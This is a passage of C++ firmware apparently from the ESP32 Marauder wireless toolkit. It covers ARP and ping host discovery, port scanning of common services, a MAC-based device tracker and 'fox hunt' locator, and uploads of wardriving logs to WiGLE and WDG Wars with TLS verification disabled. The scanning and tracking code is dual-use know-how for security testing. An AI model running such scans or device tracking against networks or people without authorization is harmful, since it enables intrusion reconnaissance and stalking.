    this->current_scan_ip = getNextIP(this->current_scan_ip, this->subnet);
  } while ((this->current_scan_ip != IPAddress(0, 0, 0, 0)) &&
           (this->current_scan_ip == this->ip_addr));

  if (this->current_scan_ip != IPAddress(0, 0, 0, 0)) {
    this->last_scan_ip = this->current_scan_ip;
  }
  return this->current_scan_ip;
}

// GCOVR_EXCL_START -- ARP discovery requires a live lwIP station interface.
static struct netif* getStationLwipNetif() {
  #ifdef HAS_IDF_3
    esp_netif_t* station = esp_netif_get_handle_from_ifkey("WIFI_STA_DEF");
    if (station == nullptr)
      return nullptr;

    return static_cast<struct netif*>(esp_netif_get_netif_impl(station));
  #else
    void* station = nullptr;
    if (tcpip_adapter_get_netif(TCPIP_ADAPTER_IF_STA, &station) != ESP_OK)
      return nullptr;

    return static_cast<struct netif*>(station);
  #endif
}

static bool findStationARP(struct netif* station, const ip4_addr_t* ip) {
  const ip4_addr_t* resolved_ip = nullptr;
  struct eth_addr* resolved_mac = nullptr;

  #ifdef HAS_IDF_3
    LOCK_TCPIP_CORE();
  #endif
  const bool found = etharp_find_addr(station, ip, &resolved_mac, &resolved_ip) >= 0;
  #ifdef HAS_IDF_3
    UNLOCK_TCPIP_CORE();
  #endif

  return found;
}

static err_t requestStationARP(struct netif* station, const ip4_addr_t* ip) {
  #ifdef HAS_IDF_3
    LOCK_TCPIP_CORE();
  #endif
  const err_t result = etharp_request(station, ip);
  #ifdef HAS_IDF_3
    UNLOCK_TCPIP_CORE();
  #endif

  return result;
}

  bool WiFiScan::readARP(IPAddress targ_ip) {
    ip4_addr_t test_ip;
    IP4_ADDR(&test_ip, targ_ip[0], targ_ip[1], targ_ip[2], targ_ip[3]);

    struct netif* netif_interface = getStationLwipNetif();
    if (netif_interface == nullptr)
      return false;

    return findStationARP(netif_interface, &test_ip);
  }

  bool WiFiScan::singleARP(IPAddress ip_addr) {
    struct netif* netif_interface = getStationLwipNetif();
    if (netif_interface == nullptr)
      return false;

    ip4_addr_t lwip_ip;
    IP4_ADDR(&lwip_ip,
              ip_addr[0],
              ip_addr[1],
              ip_addr[2],
              ip_addr[3]);

    requestStationARP(netif_interface, &lwip_ip);

    delay(250);

    if (this->readARP(ip_addr))
      return true;

    return false;
  }

  void WiFiScan::fullARP() {
    String display_string = "";
    String output_line = "";

    struct netif* netif_interface = getStationLwipNetif();
    if (netif_interface == nullptr)
      return;

    //this->arp_count = 0;

    if (this->current_scan_ip != IPAddress(0, 0, 0, 0) &&
        this->advanceScanIP() != IPAddress(0, 0, 0, 0)) {
      ip4_addr_t lwip_ip;
      IP4_ADDR(&lwip_ip,
              this->current_scan_ip[0],
              this->current_scan_ip[1],
              this->current_scan_ip[2],
              this->current_scan_ip[3]);

      requestStationARP(netif_interface, &lwip_ip);

      delay(100);

      this->arp_count++;

      if (this->arp_count >= 10) {
        delay(250);

        this->arp_count = 0;

        for (int i = 9; i >= 0; i--) {
          IPAddress check_ip = getPrevIP(this->current_scan_ip, this->subnet, i);
          display_string = "";
          output_line = "";
          if (this->readARP(check_ip)) {
            marauder::memoryGuardedAdd(ipList, check_ip);
            output_line = check_ip.toString();
            display_string.concat(output_line);
            uint8_t temp_len = display_string.length();
            for (uint8_t i = 0; i < 40 - temp_len; i++)
            {
              display_string.concat(" ");
            }
            #ifdef HAS_SCREEN
              display_obj.queueLine(display_string);
            #endif
            buffer_obj.append(output_line + "\n");
            Serial.println(output_line);
          }
        }
      }
    }

    if (this->current_scan_ip == IPAddress(0, 0, 0, 0)) {

      for (int i = this->arp_count; i > 0; i--) {
        delay(250);

        IPAddress check_ip = getPrevIP(this->last_scan_ip, this->subnet, i - 1);
        display_string = "";
        output_line = "";
        if (this->readARP(check_ip)) {
          marauder::memoryGuardedAdd(ipList, check_ip);
          output_line = check_ip.toString();
          display_string.concat(output_line);
          uint8_t temp_len = display_string.length();
          for (uint8_t i = 0; i < 40 - temp_len; i++)
          {
            display_string.concat(" ");
          }
          #ifdef HAS_SCREEN
            display_obj.queueLine(display_string);
          #endif
          buffer_obj.append(output_line + "\n");
          Serial.println(output_line);
        }
      }
      this->arp_count = 0;
      if (!this->scan_complete) {
        this->scan_complete = true;
        #ifdef HAS_SCREEN
          display_obj.queueLine("Scan complete");
        #endif
      }
    }
  }
// GCOVR_EXCL_STOP

void WiFiScan::pingScan(uint8_t scan_mode) {
  String output_line = "";

  if (scan_mode == WIFI_PING_SCAN) {
    if (this->current_scan_ip != IPAddress(0, 0, 0, 0)) {
      this->advanceScanIP();
      
      // Check if IP is alive
      if ((this->current_scan_ip != IPAddress(0, 0, 0, 0)) &&
          this->isHostAlive(this->current_scan_ip)) {
        output_line = this->current_scan_ip.toString();
        marauder::memoryGuardedAdd(ipList, this->current_scan_ip);
        this->addNetworkScanDisplayResult(String("UP ") + output_line); // GCOVR_EXCL_LINE
        buffer_obj.append(output_line + "\n");
        Serial.println(output_line);
      }
    }
    else {
      if (!this->scan_complete) {
        this->scan_complete = true;
        this->finishNetworkScanDisplay("hosts up"); // GCOVR_EXCL_LINE
      }
    }
  }
  else {
    int targ_port = 0;
    if (scan_mode == WIFI_SCAN_SSH)
      targ_port = 22;
    else if (scan_mode == WIFI_SCAN_TELNET)
      targ_port = 23;
    else if (scan_mode == WIFI_SCAN_SMTP)
      targ_port = 25;
    else if (scan_mode == WIFI_SCAN_DNS)
      targ_port = 53;
    else if (scan_mode == WIFI_SCAN_HTTP)
      targ_port = 80;
    else if (scan_mode == WIFI_SCAN_HTTPS)
      targ_port = 443;
    else if (scan_mode == WIFI_SCAN_RDP)
      targ_port = 3389;

    // GCOVR_EXCL_START -- service discovery requires a live lwIP station interface.
    if (this->current_scan_ip != IPAddress(0, 0, 0, 0)) {
      this->advanceScanIP();
      if (this->current_scan_ip == IPAddress(0, 0, 0, 0)) {
        return;
      }
      if (this->singleARP(this->current_scan_ip)) {
        Serial.println(this->current_scan_ip);
        this->portScan(scan_mode, targ_port);
      }
    }
    else {
      if (!this->scan_complete) {
        this->scan_complete = true;
        this->finishNetworkScanDisplay("hosts open"); // GCOVR_EXCL_LINE
      }
    }
    // GCOVR_EXCL_STOP
  }
}

void WiFiScan::portScan(uint8_t scan_mode, uint16_t targ_port) {
  if (scan_mode == WIFI_PORT_SCAN_ALL) {
    if (this->current_scan_port < MAX_PORT) {
      this->current_scan_port = getNextPort(this->current_scan_port);
      if (this->current_scan_port % 1000 == 0) {
        Serial.print(F("Checking IP: "));
        Serial.print(this->current_scan_ip);
        Serial.print(F(" Port: "));
        Serial.println(this->current_scan_port);
      }
      if (this->checkHostPort(this->current_scan_ip, this->current_scan_port, 100)) {
        String output_line = this->current_scan_ip.toString() + ": " + (String)this->current_scan_port;
        this->addNetworkScanDisplayResult(String("OPEN ") + output_line); // GCOVR_EXCL_LINE
        Serial.println(output_line);
        buffer_obj.append(output_line + "\n");
      }
    }
    else {
      if (!this->scan_complete) {
        this->scan_complete = true;
        this->finishNetworkScanDisplay("ports open"); // GCOVR_EXCL_LINE
      }
    }
  }

  else {
    if (this->checkHostPort(this->current_scan_ip, targ_port, 100)) {
      String output_line = this->current_scan_ip.toString() + ": " + (String)targ_port;
      this->addNetworkScanDisplayResult(String("OPEN ") + output_line); // GCOVR_EXCL_LINE
      Serial.println(output_line);
      buffer_obj.append(output_line + "\n");
    }
  }
}

void WiFiScan::updateTrackerUI() {
  MacEntry ui_list[10];
  uint8_t n = this->build_top10_for_ui(ui_list, MacSortMode::MOST_FRAMES);

  #ifdef HAS_SCREEN

    display_obj.tft.setCursor(0, (STATUS_BAR_WIDTH * 1) + CHAR_WIDTH + EXT_BUTTON_WIDTH + 1);

    display_obj.tft.setTextColor(TFT_RED, TFT_BLACK);
    display_obj.tft.print("FOLLOW");
    display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
    display_obj.tft.print(" | WIFI | ");
    display_obj.tft.setTextColor(TFT_CYAN, TFT_BLACK);
    display_obj.tft.print("BLE");

  
    display_obj.tft.fillRect(0,
                            (STATUS_BAR_WIDTH * 2) + CHAR_WIDTH - 1 + EXT_BUTTON_WIDTH,
                            TFT_WIDTH,
                            TFT_HEIGHT - STATUS_BAR_WIDTH + 1,
                            TFT_BLACK);
    display_obj.tft.setCursor(0, (STATUS_BAR_WIDTH * 2) + CHAR_WIDTH + EXT_BUTTON_WIDTH);
    display_obj.tft.setTextSize(1);
  #endif

  Serial.println(F("---------------"));

  for (int i = 0; i < n; i++) {
    if (ui_list[i].following) {
      #ifdef HAS_SCREEN
        display_obj.tft.setTextColor(TFT_RED, TFT_BLACK);
      #endif
      Serial.print(F("FOLLOWING "));
    }
    else if (ui_list[i].bt) {
      #ifdef HAS_SCREEN
        display_obj.tft.setTextColor(TFT_CYAN, TFT_BLACK);
      #endif
    }
    else {
      #ifdef HAS_SCREEN
        display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
      #endif
    }

    #ifdef HAS_SCREEN
      #ifndef HAS_MINI_SCREEN
        display_obj.tft.println((String)ui_list[i].rssi + " " + screenMac(macToString(ui_list[i].mac)) + " Tx: " + (String)ui_list[i].frame_count + " " + (String)((millis() - ui_list[i].last_seen_ms) / 1000) + "s " + (String)ui_list[i].dloc);
      #else
        String mac_str = screenMac(macToString(ui_list[i].mac));
        display_obj.tft.println(mac_str.substring(mac_str.length() / 2) + " Tx: " + (String)ui_list[i].frame_count + " " + (String)((millis() - ui_list[i].last_seen_ms) / 1000) + "s ");
      #endif
    #endif

    Serial.print(macToString(ui_list[i].mac));
    Serial.println(" Frames: " + (String)ui_list[i].frame_count + " Last Seen: " + (String)((millis() - ui_list[i].last_seen_ms) / 1000) + "s");
  }
}

void WiFiScan::displayTransmitRate() {
  String displayString = "";
  String displayString2 = "";
  displayString.concat(text18);
  displayString.concat(packets_sent);
  for (int x = 0; x < STANDARD_FONT_CHAR_LIMIT; x++)
    displayString2.concat(" ");
  #ifdef HAS_SCREEN
    display_obj.tft.setTextColor(TFT_GREEN, TFT_BLACK);
    display_obj.showCenterText(displayString2.c_str(), TFT_HEIGHT / 2);
    display_obj.showCenterText(displayString.c_str(), TFT_HEIGHT / 2);
  #endif
}

uint16_t WiFiScan::rssiToColor(int8_t rssi) {
  if (rssi >= -25)
    return TFT_GREEN;
  else if (rssi < -25 && rssi >= -50)
    return TFT_YELLOW;
  else if (rssi < -50 && rssi > -74)
    return TFT_ORANGE;
  else
    return TFT_RED;
}

#ifdef HAS_DIRECT_UPLOAD
  // GCOVR_EXCL_START -- host tests do not provide a TFT implementation.
  #ifdef HAS_SCREEN
  void WiFiScan::drawUploadProgress(const char* service, uint8_t percent, bool waiting) {
    const uint8_t safePercent = min(percent, (uint8_t)100);
    const uint16_t accent = waiting ? TFT_YELLOW : TFT_CYAN;
    const int margin = 8;
    const int barX = margin;
    const int barW = TFT_WIDTH - (margin * 2);

    if ((safePercent == 0) || waiting)
      display_obj.tft.fillScreen(TFT_BLACK);

    display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);

    #ifdef HAS_MINI_SCREEN
      if ((safePercent == 0) || waiting) {
        display_obj.tft.setTextSize(1);
        display_obj.showCenterText(service, 10, true);
        display_obj.tft.setTextColor(accent, TFT_BLACK);
        display_obj.showCenterText(waiting ? "VERIFYING" : "UPLOADING", 28, true);
      }

      String percentText = String(safePercent) + "%";
      display_obj.tft.fillRect(0, 46, TFT_WIDTH, 20, TFT_BLACK);
      display_obj.tft.setTextSize(2);
      display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
      display_obj.showCenterText(percentText.c_str(), 48, false, 2);

      const int barY = TFT_HEIGHT - 18;
      display_obj.tft.drawRoundRect(barX, barY, barW, 10, 3, TFT_DARKGREY);
      display_obj.tft.fillRect(barX + 2, barY + 2, barW - 4, 6, TFT_BLACK);
      display_obj.tft.fillRoundRect(barX + 2, barY + 2,
                                    ((barW - 4) * safePercent) / 100, 6, 2, accent);
    #else
      if ((safePercent == 0) || waiting) {
        display_obj.tft.drawRoundRect(margin, margin, TFT_WIDTH - (margin * 2),
                                      TFT_HEIGHT - (margin * 2), 10, TFT_DARKGREY);

        display_obj.tft.setTextSize(2);
        display_obj.tft.setTextColor(accent, TFT_BLACK);
        display_obj.showCenterText(service, TFT_HEIGHT / 6, false, 2);

        display_obj.tft.setTextSize(1);
        display_obj.tft.setTextColor(TFT_LIGHTGREY, TFT_BLACK);
        display_obj.showCenterText(waiting ? "VERIFYING SERVER RESPONSE" : "SECURE LOG UPLOAD",
                                   TFT_HEIGHT / 3, true);
      }

      const int packetY = TFT_HEIGHT / 2;
      const int packetGap = max(12, TFT_WIDTH / 12);
      const int packetStart = (TFT_WIDTH / 2) - packetGap;
      for (uint8_t i = 0; i < 3; i++) {
        const uint16_t packetColor = (i <= ((safePercent / 10) % 3)) ? accent : TFT_DARKGREY;
        display_obj.tft.fillCircle(packetStart + (i * packetGap), packetY, 4, packetColor);
      }

      String percentText = String(safePercent) + "%";
      display_obj.tft.fillRect(0, (TFT_HEIGHT * 3) / 5, TFT_WIDTH, 20, TFT_BLACK);
      display_obj.tft.setTextSize(2);
      display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
      display_obj.showCenterText(percentText.c_str(), (TFT_HEIGHT * 3) / 5, false, 2);

      const int barY = TFT_HEIGHT - 38;
      display_obj.tft.drawRoundRect(barX, barY, barW, 16, 5, TFT_DARKGREY);
      display_obj.tft.fillRect(barX + 3, barY + 3, barW - 6, 10, TFT_BLACK);
      display_obj.tft.fillRoundRect(barX + 3, barY + 3,
                                    ((barW - 6) * safePercent) / 100, 10, 3, accent);
    #endif
  }
  #endif
  // GCOVR_EXCL_STOP

  bool WiFiScan::sidecarExists(String filePath, String service) {
    return SD.exists(filePath + "." + service);
  }

  void WiFiScan::writeSidecar(String filePath, String service) {
    String sidecarPath = filePath + "." + service;
    File f = SD.open(sidecarPath, FILE_WRITE);
    if (f) {
      #ifdef HAS_GPS
        f.println("uploaded=" + gps_obj.getDatetime());
      #else
        f.println("uploaded_uptime_ms=" + String(millis()));
      #endif
      f.close();
      Serial.println("[UPLOAD] Sidecar written: " + sidecarPath);
    } else {
      Serial.println("[UPLOAD] Could not write sidecar: " + sidecarPath);
    }
  }

  bool WiFiScan::uploadFile(String filePath, bool retry, uint8_t upload_type) {
    #ifdef HAS_SCREEN
    display_obj.clearScreen();
    display_obj.showCenterText(String("Uploading " + filePath).c_str(), TFT_HEIGHT / 2, true);
    #endif
    delay(1000);
    
    Serial.println("[UPLOAD] uploadFile: " + filePath +
                (retry ? " (retry)" : ""));

    bool wigle_already = !retry && this->sidecarExists(filePath, "wigle");
    bool wdg_already   = !retry && this->sidecarExists(filePath, "wdg");

    bool wigle_ok = wigle_already;
    bool wdg_ok   = wdg_already;

    if ((upload_type == WIGLE_UPLOAD) || (upload_type == BOTH_UPLOAD)) {
      if (!wigle_already) {
        Serial.println("[UPLOAD] Uploading to WiGLE: " + filePath);
        wigle_ok = this->wigleUpload(filePath);
        if (wigle_ok) {
          this->writeSidecar(filePath, "wigle");
          Serial.println("[UPLOAD] WiGLE upload succeeded");
        } else {
          Serial.println("[UPLOAD] WiGLE upload failed");
        }
      } else {
        Serial.println("[UPLOAD] WiGLE already uploaded, skipping");
      }
    }

    if ((upload_type == WDG_UPLOAD) || (upload_type == BOTH_UPLOAD)) {
      if (!wdg_already) {
        Serial.println("[UPLOAD] Uploading to WDG Wars: " + filePath);
        wdg_ok = this->wdgwarsUpload(filePath);
        if (wdg_ok) {
          this->writeSidecar(filePath, "wdg");
          Serial.println("[UPLOAD] WDG Wars upload succeeded");
        } else {
          Serial.println("[UPLOAD] WDG Wars upload failed");
        }
      } else {
        Serial.println("[UPLOAD] WDG Wars already uploaded, skipping");
      }
    }

    if (upload_type == WIGLE_UPLOAD)
      return wigle_ok;
    else if (upload_type == WDG_UPLOAD)
      return wdg_ok;
    else if (upload_type == BOTH_UPLOAD)
      return wigle_ok && wdg_ok;
    
    return false;
  }

  // Upload one log file to WDG Wars.
  // Mirrors backendUpload() but uses X-API-Key auth and wdgwars.pl endpoint.
  bool WiFiScan::wdgwarsUpload(String filePath) {
    bool gotAny = false;

    #ifdef HAS_SCREEN
    this->drawUploadProgress("WDG WARS", 0); // GCOVR_EXCL_LINE
    #endif
    delay(100);

    if (!SD.exists(filePath)) {
      #ifdef HAS_SCREEN
      display_obj.showCenterText(String(filePath + " not found").c_str(), TFT_HEIGHT / 2, true);
      delay(2000);
      #endif
      Serial.println("[WDG] File not found: " + filePath);
      return false;
    }

    String apiKey = settings_obj.loadSetting<String>(WDG_KEY_NAME);
    if (apiKey.isEmpty()) {
      #ifdef HAS_SCREEN
      display_obj.clearScreen();
      display_obj.showCenterText("No WDG API key", TFT_HEIGHT / 2, true);
      delay(2000);
      #endif
      Serial.println("[WDG] No WDG Wars API key configured");
      return false;
    }

    File fileToUpload = SD.open(filePath);
    if (!fileToUpload) {
      #ifdef HAS_SCREEN
      display_obj.clearScreen();
      display_obj.showCenterText("Could not open file", TFT_HEIGHT / 2, true);
      delay(2000);
      #endif
      Serial.println("[WDG] Could not open: " + filePath);
      return false;
    }

    // Build multipart body
    String boundary   = "----ESP32BOUNDARY";
    String part1      = "--" + boundary + "\r\n";
    part1 += "Content-Disposition: form-data; name=\"file\"; filename=\"" +
            filePath + "\"\r\n";
    part1 += "Content-Type: application/octet-stream\r\n\r\n";
    String part2      = "\r\n--" + boundary + "--\r\n";
    int totalLength   = part1.length() + fileToUpload.size() + part2.length();

    Serial.println("[WDG] File size: " + String(fileToUpload.size()));
    Serial.println("[WDG] Total length: " + String(totalLength));

    client->setInsecure();
    client->setTimeout(5000);

    if (!client->connect("wdgwars.pl", 443)) {
      fileToUpload.close();
      client->stop();
      #ifdef HAS_SCREEN
      display_obj.clearScreen();
      display_obj.showCenterText("WDG connect fail", TFT_HEIGHT / 2, true);
      delay(2000);
      #endif
      Serial.println("[WDG] Failed to connect to wdgwars.pl");
      return false;
    }

    // HTTP request
    client->println("POST /api/v2/upload-csv HTTP/1.1");
    client->println("Host: wdgwars.pl");
    client->println("User-Agent: ESP32Uploader/1.0");
    client->println("Accept: application/json");
    client->println("X-API-Key: " + apiKey);
    client->println("Content-Type: multipart/form-data; boundary=" + boundary);
    client->print("Content-Length: ");
    client->println(totalLength);
    client->println();

    // Send body
    client->print(part1);

    marauder::UploadStreamBuffer uploadBuffer;
    if (!uploadBuffer) {
      fileToUpload.close();
      client->stop();
      Serial.println("[WDG] Could not allocate upload buffer");
      return false;
    }
    size_t totalSent = 0;
    uint8_t pct = 0;

    while (fileToUpload.available()) {
      size_t n = fileToUpload.read(uploadBuffer.data(), uploadBuffer.size());
      totalSent += n;
      client->write(uploadBuffer.data(), n);
      pct = (totalSent * 100) / fileToUpload.size();
      #ifdef HAS_SCREEN
      this->drawUploadProgress("WDG WARS", pct); // GCOVR_EXCL_LINE
      #endif
    }

    client->print(part2);
    client->flush();
    fileToUpload.close();

    Serial.println("[WDG] Bytes sent: " + String(totalSent));

    #ifdef HAS_SCREEN
      this->drawUploadProgress("WDG WARS", 100, true); // GCOVR_EXCL_LINE
    #endif

    // Read response
    String response;
    unsigned long t = millis();
    while (millis() - t < 5000) {
      while (client->available()) {
        gotAny = true;
        char c = client->read();
        Serial.print(c);
        response += c;
      }
      //if (!client->connected() && !client->available())
      //  break;
      if (gotAny && !client->connected()) {
        break;
      }

      delay(10);
    }

    Serial.println();

    client->stop();

    // Capture first 200 chars of response for log viewer
    String respTrunc = response.length() > 200 ? response.substring(0, 200) : response;
    Serial.println("[WDG] Response: " + respTrunc);

    // WDG Wars returns 200 on success
    bool ok = response.indexOf("202 Accepted") >= 0 ||
    response.indexOf("\"ok\":true") >= 0;
    if (!ok) {
      char errorReason[64];
      if (!extractWdgErrorReason(response.c_str(), errorReason, sizeof(errorReason)))
        strncpy(errorReason, "Server rejected upload", sizeof(errorReason));
      errorReason[sizeof(errorReason) - 1] = '\0';
      Serial.println(response);

      #ifdef HAS_SCREEN
        display_obj.clearScreen();
        display_obj.tft.setTextSize(1);
        display_obj.tft.setTextColor(TFT_RED, TFT_BLACK);
        display_obj.showCenterText("WDG Failed", TFT_HEIGHT / 3, true);

        #ifdef HAS_MINI_SCREEN
          String displayReason = String(errorReason).substring(0, STANDARD_FONT_CHAR_LIMIT);
          display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
          display_obj.showCenterText(displayReason.c_str(), TFT_HEIGHT / 2, true);
        #else
          String displayReason = String(errorReason).substring(0, STANDARD_FONT_CHAR_LIMIT * 2);
          int splitAt = displayReason.length();
          if (splitAt > STANDARD_FONT_CHAR_LIMIT) {
            splitAt = STANDARD_FONT_CHAR_LIMIT;
            while (splitAt > 0 && displayReason.charAt(splitAt) != ' ')
              splitAt--;
            if (splitAt == 0)
              splitAt = STANDARD_FONT_CHAR_LIMIT;
          }
          String firstLine = displayReason.substring(0, splitAt);
          String secondLine = displayReason.substring(splitAt);
          secondLine.trim();
          display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
          display_obj.showCenterText(firstLine.c_str(), TFT_HEIGHT / 2, true);
          if (!secondLine.isEmpty())
            display_obj.showCenterText(secondLine.c_str(), TFT_HEIGHT / 2 + TEXT_HEIGHT, true);
        #endif
        delay(3000);
      #else
        delay(1000);
      #endif
    } else {
      #ifdef HAS_SCREEN
        display_obj.clearScreen();
        display_obj.showCenterText("WDG OK", TFT_HEIGHT / 2, true);
      #endif
      delay(1000);
    }

    return ok;
  }

  // Upload one log file to Wigle
  bool WiFiScan::wigleUpload(String filePath) {
    bool gotAny = false;

    #ifdef HAS_SCREEN
    this->drawUploadProgress("WiGLE", 0); // GCOVR_EXCL_LINE
    #endif

    delay(100);

    if (!SD.exists(filePath)) {
      #ifdef HAS_SCREEN
      display_obj.clearScreen();
      display_obj.showCenterText(String(filePath + " not found").c_str(), TFT_HEIGHT / 2, true);
      delay(2000);
      #endif
      Serial.println("File does not exist: " + filePath);
      return false;
    }

    File fileToUpload = SD.open(filePath);
    if (!fileToUpload) {
      #ifdef HAS_SCREEN
      display_obj.clearScreen();
      display_obj.showCenterText("Could not open file", TFT_HEIGHT / 2, true);
      delay(2000);
      #endif
      Serial.println("Could not open file: " + filePath);
      return false;
    }

    // Load credentials
    String username = settings_obj.loadSetting<String>("wu");
    String token = settings_obj.loadSetting<String>("wt");
    if (username.isEmpty() || token.isEmpty()) {
      fileToUpload.close();
      #ifdef HAS_SCREEN
      display_obj.clearScreen();
      display_obj.showCenterText("No wigle creds", TFT_HEIGHT / 2, true);
      delay(2000);
      #endif
      Serial.println("Missing wigle credentials");
      return false;
    }

    //Serial.println("Username: " + username);
    //Serial.println("Token: " + token);

    String boundary = "----ESP32BOUNDARY";
    String contentType = "multipart/form-data; boundary=" + boundary;

    // Build parts
    String part1 = "--" + boundary + "\r\n";
    part1 += "Content-Disposition: form-data; name=\"file\"; filename=\"" + filePath + "\"\r\n";
    part1 += "Content-Type: application/octet-stream\r\n\r\n";

    String part2 = "\r\n--" + boundary + "\r\n";
    part2 += "Content-Disposition: form-data; name=\"donate\"\r\n\r\non\r\n";

    String part3 = "--" + boundary + "--\r\n";

    int totalLength = part1.length() + fileToUpload.size() + part2.length() + part3.length();

    Serial.println("part1.length(): " + String(part1.length()));
    Serial.println("fileToUpload.size(): " + String(fileToUpload.size()));
    Serial.println("part2.length(): " + String(part2.length()));
    Serial.println("part3.length(): " + String(part3.length()));
    Serial.println("Total Content-Length: " + String(totalLength));

    Serial.print("File size: ");
    Serial.println(fileToUpload.size());

    client->setInsecure();
    client->setTimeout(5000);

    if (!client->connect("api.wigle.net", 443)) {
      fileToUpload.close();
      //delete client;
      client->stop();
      #ifdef HAS_SCREEN
      display_obj.clearScreen();
      display_obj.showCenterText("Could not connect", TFT_HEIGHT / 2, true);
      delay(2000);
      #endif
      Serial.println("Failed to connected to api.wigle.net");
      return false;
    }

    Serial.println("Connected");

    // Compose headers
    String auth = base64Encode(username + ":" + token);

    Serial.println("Finished encoding");

    client->println("POST /api/v2/file/upload HTTP/1.1");
    client->println("Host: api.wigle.net");
    client->println("User-Agent: ESP32Uploader/1.0");
    client->println("Accept: application/json");
    client->println("Authorization: Basic " + auth);
    client->println("Content-Type: " + contentType);
    client->print("Content-Length: ");
    client->println(totalLength);
    client->println();
    delay(100);

    Serial.println("Finished sending header");

    // Send body
    client->print(part1);
    marauder::UploadStreamBuffer uploadBuffer;
    if (!uploadBuffer) {
      fileToUpload.close();
      client->stop();
      Serial.println("[WIGLE] Could not allocate upload buffer");
      return false;
    }

    Serial.println("Finished sending part1");

    uint8_t percent_sent = 0;

    size_t totalBytesSent = 0;
    while (fileToUpload.available()) {
      size_t bytesRead = fileToUpload.read(uploadBuffer.data(), uploadBuffer.size());
      totalBytesSent += bytesRead;
      Serial.print("Writing ");
      Serial.print(totalBytesSent);
      Serial.println(" bytes...");
      percent_sent = (totalBytesSent * 100) / fileToUpload.size();
      #ifdef HAS_SCREEN
      this->drawUploadProgress("WiGLE", percent_sent); // GCOVR_EXCL_LINE
      #endif
      client->write(uploadBuffer.data(), bytesRead);
    }

    Serial.println("Uploaded file bytes: " + String(totalBytesSent));

    client->print(part2);
    client->print(part3);
    client->flush();

    Serial.println("Finished sending part2 and part3");

    #ifdef HAS_SCREEN
      this->drawUploadProgress("WiGLE", 100, true); // GCOVR_EXCL_LINE
    #endif

    fileToUpload.close();

    // Read response
    String response;
    unsigned long timeout = millis();
    while (millis() - timeout < 5000) {
      while (client->available()) {
        gotAny = true;
        char c = client->read();
        Serial.print(c);
        response += c;
      }

      if (gotAny && !client->connected()) {
        break;
      }


      delay(10);
    }

    Serial.println();

    if (!gotAny) {
      Serial.println("[WIGLE] No response bytes received");
    }

    if (millis() - timeout >= 5000)
      Serial.println("Timeout reached");
    if (!client->connected())
      Serial.println("Client disconnected");
        
    client->stop();

    String respTrunc = response.length() > 200 ? response.substring(0, 200) : response;
    Serial.println("[WIGLE] Response: " + respTrunc);

    bool ok = response.indexOf("200 OK") >= 0;
    #ifdef HAS_SCREEN
    display_obj.clearScreen();
    display_obj.showCenterText(ok ? "WIGLE OK" : "WIGLE Failed", TFT_HEIGHT / 2, true);
    #endif

    if (!ok)
      Serial.println(response);

    return ok;
  }
#endif

void WiFiScan::setFoxHuntTarget(const uint8_t mac[6], const String& name, int8_t rssi, uint8_t channel, bool bluetooth, const String& advertised_address) {
  memcpy(this->fox_hunt_target.mac, mac, sizeof(this->fox_hunt_target.mac));
  this->fox_hunt_target.name = name;
  this->fox_hunt_target.rssi = rssi;
  this->fox_hunt_target.channel = channel;
  this->fox_hunt_target.bluetooth = bluetooth;
  this->fox_hunt_target.active = true;
  this->fox_hunt_target.last_seen_ms = millis();
  this->fox_hunt_target.advertised_address = advertised_address;
  this->fox_hunt_target.advertised_address.toUpperCase();
  if (marauder::foxHuntShouldUpdateChannel(bluetooth, channel))
    this->set_channel = channel;
}

bool WiFiScan::updateFoxHuntRssi(const uint8_t mac[6], int8_t rssi, uint8_t channel) {
  if (!this->fox_hunt_target.active)
    return false;

  if (!marauder::foxHuntMacMatches(this->fox_hunt_target.mac, mac))
    return false;

  this->fox_hunt_target.rssi = rssi;
  this->fox_hunt_target.last_seen_ms = millis();
  if (marauder::foxHuntShouldUpdateChannel(this->fox_hunt_target.bluetooth, channel))
    this->fox_hunt_target.channel = channel;
  return true;
}

bool WiFiScan::updateBluetoothFoxHuntRssi(const uint8_t mac[6], const String& advertised_address, int8_t rssi) {
  if (!this->fox_hunt_target.active || !this->fox_hunt_target.bluetooth)
    return false;

  if (this->updateFoxHuntRssi(mac, rssi))
    return true;

  String normalized_address = advertised_address;
  normalized_address.toUpperCase();
  if ((this->fox_hunt_target.advertised_address.length() == 0) ||
      (normalized_address != this->fox_hunt_target.advertised_address))
    return false;

  this->fox_hunt_target.rssi = rssi;
  this->fox_hunt_target.last_seen_ms = millis();
  return true;
}

size_t WiFiScan::getPineScanCount() const {
  return this->confirmed_pinescan->size();
}

String WiFiScan::getPineScanLabel(size_t index) const {
  if (index >= this->confirmed_pinescan->size())
    return "";
  const ConfirmedPineScan& target = this->confirmed_pinescan->get(index);
  return String(target.rssi) + " " + target.essid;
}

int8_t WiFiScan::getPineScanRssi(size_t index) const {
  return index < this->confirmed_pinescan->size() ? this->confirmed_pinescan->get(index).rssi : -128;
}

uint8_t WiFiScan::getPineScanChannel(size_t index) const {
  return index < this->confirmed_pinescan->size() ? this->confirmed_pinescan->get(index).channel : 0;
}

bool WiFiScan::selectPineScanFoxTarget(size_t index) {
  if (index >= this->confirmed_pinescan->size())
    return false;
  const ConfirmedPineScan& target = this->confirmed_pinescan->get(index);
  this->setFoxHuntTarget(target.mac, target.essid, target.rssi, target.channel, false);
  return true;
}

size_t WiFiScan::getMultiSSIDCount() const {
  return this->confirmed_multissid->size();
}

String WiFiScan::getMultiSSIDLabel(size_t index) const {
  if (index >= this->confirmed_multissid->size())
    return "";
  const ConfirmedMultiSSID& target = this->confirmed_multissid->get(index);
  return String(target.rssi) + " " + target.essid;
}

int8_t WiFiScan::getMultiSSIDRssi(size_t index) const {
  return index < this->confirmed_multissid->size() ? this->confirmed_multissid->get(index).rssi : -128;
}

uint8_t WiFiScan::getMultiSSIDChannel(size_t index) const {
  return index < this->confirmed_multissid->size() ? this->confirmed_multissid->get(index).channel : 0;
}

bool WiFiScan::selectMultiSSIDFoxTarget(size_t index) {
  if (index >= this->confirmed_multissid->size())
    return false;
  const ConfirmedMultiSSID& target = this->confirmed_multissid->get(index);
  this->setFoxHuntTarget(target.mac, target.essid, target.rssi, target.channel, false);
  return true;
}

void WiFiScan::runFoxHunt(uint32_t currentTime) {
  #ifdef HAS_SCREEN
    if (currentTime - this->last_ui_update >= 100)
